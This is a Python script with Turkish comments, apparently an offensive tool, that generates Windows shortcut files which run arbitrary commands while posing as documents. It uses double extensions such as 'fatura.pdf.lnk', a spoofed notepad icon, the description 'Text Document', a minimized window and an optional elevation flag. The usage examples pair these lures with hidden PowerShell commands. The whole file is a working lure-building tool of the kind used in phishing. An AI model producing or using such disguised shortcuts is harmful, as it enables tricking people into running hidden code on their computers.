# lnk_forge.py - Komut argumanli, gizli pencereli, ikon/uzanti kamufleli LNK uretici
# Windows + pywin32 gerekir: pip install pywin32
#
# Kullanim (cmd'de tirnak iskencesinden kurtulmak icin --cmd-file onerilir):
#   python lnk_forge.py --cmd "calc.exe"
#   python lnk_forge.py --cmd-file cmd.txt --name fatura --ext pdf --hidden
#   python lnk_forge.py --cmd "notepad.exe" --admin --icon "shell32.dll,1"
#
# cmd.txt icine (tirnaklar dahil, oldugu gibi):
#   powershell -NoP -W Hidden -c "whoami > %TEMP%\out.txt"
#
# Notlar:
#   - --hidden komutu SARMALAMAZ; sadece WindowStyle=7 yazar.
#     Gercek gizlemeyi hedefin kendi bayragi yapar (powershell -W Hidden, wscript, pythonw).
#   - RunAsUser (0x20) disinda LNK baytina dokunulmaz; IsUnicode (0x80) bozulmaz.
#   - Ayni isimde LNK varsa once silinir, sonra yazilir.
#   - Save() hatasi alinirsa TargetPath/Arguments/WorkingDirectory ekrana basar.

import argparse
import os
import shutil
import sys

try:
    import win32com.client
except ImportError:
    sys.exit("pywin32 yok: pip install pywin32")


# ---------- yardimcilar ----------

def default_desktop() -> str:
    d = os.path.join(os.path.expanduser("~"), "Desktop")
    if not os.path.isdir(d):
        d = os.path.join(os.path.expanduser("~"), "Masaüstü")
    return d


def split_cmd(cmd: str):
    """
    'powershell -NoP -W Hidden -c "whoami"' -> ('powershell', '-NoP -W Hidden -c "whoami"')
    'calc.exe'                                -> ('calc.exe', '')
    '"C:\\Program Files\\x.exe" -a'           -> ('C:\\Program Files\\x.exe', '-a')
    """
    cmd = cmd.strip()
    if not cmd:
        raise ValueError("bos komut")

    if cmd[0] == '"':
        end = cmd.find('"', 1)
        if end == -1:
            raise ValueError("kapanmamis tirnak (ilk token)")
        target = cmd[1:end]
        args = cmd[end + 1:].strip()
    else:
        parts = cmd.split(None, 1)
        target = parts[0]
        args = parts[1] if len(parts) > 1 else ""

    # sondaki ters slash'i temizle (resolve_target'i sasirtmasin)
    target = target.rstrip("\\/") or target
    return target, args


def resolve_target(target: str) -> str:
    """Kisa adlari (calc.exe, powershell.exe) bilinen dizinlerde ve PATH'te arar."""
    if os.path.isabs(target) and os.path.exists(target):
        return target

    sysroot = os.environ.get("SystemRoot", r"C:\Windows")
    search_dirs = [
        os.path.join(sysroot, "System32"),
        os.path.join(sysroot, "System32", "WindowsPowerShell", "v1.0"),
        os.path.join(sysroot, "System32", "Wbem"),
        sysroot,
    ]
    for d in search_dirs:
        cand = os.path.join(d, target)
        if os.path.exists(cand):
            return cand

    found = shutil.which(target)
    if found:
        return found
    return target  # cozemediysek oldugu gibi birak (Windows PATH uzerinden cozer)


def build_lnk(
    out_dir: str,
    base_name: str,
    ext: str,
    cmd: str,
    icon: str,
    hidden: bool,
    window_style: int,
    description: str,
    run_as_admin: bool,
) -> str:
    target, args = split_cmd(cmd)
    target = resolve_target(target)

    lnk_name = f"{base_name}.{ext}.lnk" if ext else f"{base_name}.lnk"
    lnk_path = os.path.join(out_dir, lnk_name)

    if os.path.exists(lnk_path):
        try:
            os.remove(lnk_path)
        except OSError as e:
            raise SystemExit(f"[-] {lnk_path} silinemedi: {e}")

    workdir = os.path.dirname(target) or out_dir

    shell = win32com.client.Dispatch("WScript.Shell")
    sc = shell.CreateShortCut(lnk_path)
    sc.TargetPath       = target
    sc.Arguments        = args
    sc.WorkingDirectory = workdir
    sc.IconLocation     = icon
    sc.Description      = description
    sc.WindowStyle      = window_style  # 1 normal, 3 maximized, 7 minimized

    try:
        sc.Save()
    except Exception as e:
        raise SystemExit(
            f"[-] LNK yazilamadi: {e}\n"
            f"    TargetPath       = {target!r}\n"
            f"    Arguments        = {args!r}\n"
            f"    WorkingDirectory = {workdir!r}\n"
            f"    lnk_path         = {lnk_path!r}\n"
            f"    IconLocation     = {icon!r}"
        )

    if run_as_admin:
        _patch_run_as_admin(lnk_path)

    _verify_lnk(lnk_path)
    return lnk_path


def _patch_run_as_admin(path: str) -> None:
    """
    Sadece RunAsUser (0x20) bitini ekler. IsUnicode (0x80) bitine DOKUNMAZ —
    WScript.Shell zaten Unicode yazar; elle set etmek LNK string bolumlerini bozar.
    """
    with open(path, "rb") as f:
        data = bytearray(f.read())
    if len(data) < 0x4C:
        return
    flags = int.from_bytes(data[0x14:0x18], "little")
    flags |= 0x00000020  # RunAsUser
    data[0x14:0x18] = flags.to_bytes(4, "little")
    with open(path, "wb") as f:
        f.write(data)


def _verify_lnk(path: str) -> None:
    """LNK magic (0x4C 0x00 0x00 0x00) ve CLSID dogrular."""
    with open(path, "rb") as f:
        head = f.read(0x4C)
    if len(head) < 0x4C:
        raise SystemExit(f"[-] {path} cok kisa, LNK bozuk olabilir")
    magic = int.from_bytes(head[0x00:0x04], "little")
    if magic != 0x0000004C:
        raise SystemExit(f"[-] {path} gecersiz LNK header (magic=0x{magic:08X})")
    guid = head[0x04:0x14]
    expected = bytes([
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
        0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
    ])
    if guid != expected:
        raise SystemExit(f"[-] {path} gecersiz LNK CLSID")


# ---------- CLI ----------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Komut argumanli LNK uretici (calc, powershell, cmd vb.)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Ornekler:\n"
            "  python lnk_forge.py --cmd \"calc.exe\"\n"
            "  python lnk_forge.py --cmd-file cmd.txt --name rapor --ext pdf --hidden\n"
            "  python lnk_forge.py --cmd \"notepad.exe\" --admin --icon \"imageres.dll,102\"\n"
            "\n"
            "cmd.txt ornegi (tirnaklar oldugu gibi, kacissiz):\n"
            "  powershell -NoP -W Hidden -c \"whoami > %TEMP%\\out.txt\"\n"
        ),
    )
    src = p.add_mutually_exclusive_group(required=True)
    src.add_argument("--cmd", help="Calistirilacak komut (tirnakli olabilir)")
    src.add_argument("--cmd-file", help="Komutu bu dosyadan oku (tirnak kacisi derdi biter)")
    p.add_argument("--name", default="belge", help="Dosya taban adi (varsayilan: belge)")
    p.add_argument("--ext", default="txt", help="Gorunen uzanti (varsayilan: txt). Bos verirsen gizlenmez.")
    p.add_argument("--icon", default="shell32.dll,70", help="IconLocation (varsayilan shell32.dll,70 = not defteri)")
    p.add_argument("--out", default=None, help="Cikis dizini (varsayilan: Masaustu)")
    p.add_argument("--hidden", action="store_true",
                   help="WindowStyle=7 (minimized). Gercek gizleme hedefin kendi bayragiyla (powershell -W Hidden)")
    p.add_argument("--window-style", type=int, default=1, choices=[1, 3, 7],
                   help="1 normal, 3 max, 7 min")
    p.add_argument("--desc", default="Text Document", help="LNK aciklamasi")
    p.add_argument("--admin", action="store_true", help="RunAsUser bayragini set et (UAC tetikler)")
    return p.parse_args()


def main() -> None:
    a = parse_args()

    cmd = a.cmd
    if a.cmd_file:
        try:
            with open(a.cmd_file, "r", encoding="utf-8") as f:
                cmd = f.read().strip()
        except OSError as e:
            sys.exit(f"[-] {a.cmd_file} okunamadi: {e}")
        if not cmd:
            sys.exit(f"[-] {a.cmd_file} bos")

    out_dir = a.out or default_desktop()
    os.makedirs(out_dir, exist_ok=True)

    # --hidden: komutu SARMALAMA. Gizlemeyi hedefin kendisi yapar.
    effective_style = 7 if a.hidden else a.window_style

    try:
        path = build_lnk(
            out_dir=out_dir,
            base_name=a.name,
            ext=a.ext,
            cmd=cmd,
            icon=a.icon,
            hidden=a.hidden,
            window_style=effective_style,
            description=a.desc,
            run_as_admin=a.admin,
        )
    except (ValueError, SystemExit) as e:
        print(f"[-] {e}")
        sys.exit(1)

    print(f"[+] LNK       : {path}")
    print(f"[+] Gorunen   : {a.name}.{a.ext}" if a.ext else f"[+] Gorunen   : {a.name}")
    print(f"[+] Komut     : {cmd}")
    print(f"[+] Icon      : {a.icon}")
    print(f"[+] Hidden    : {a.hidden} (WindowStyle={effective_style})")
    print(f"[+] Admin     : {a.admin}")


if __name__ == "__main__":
    main()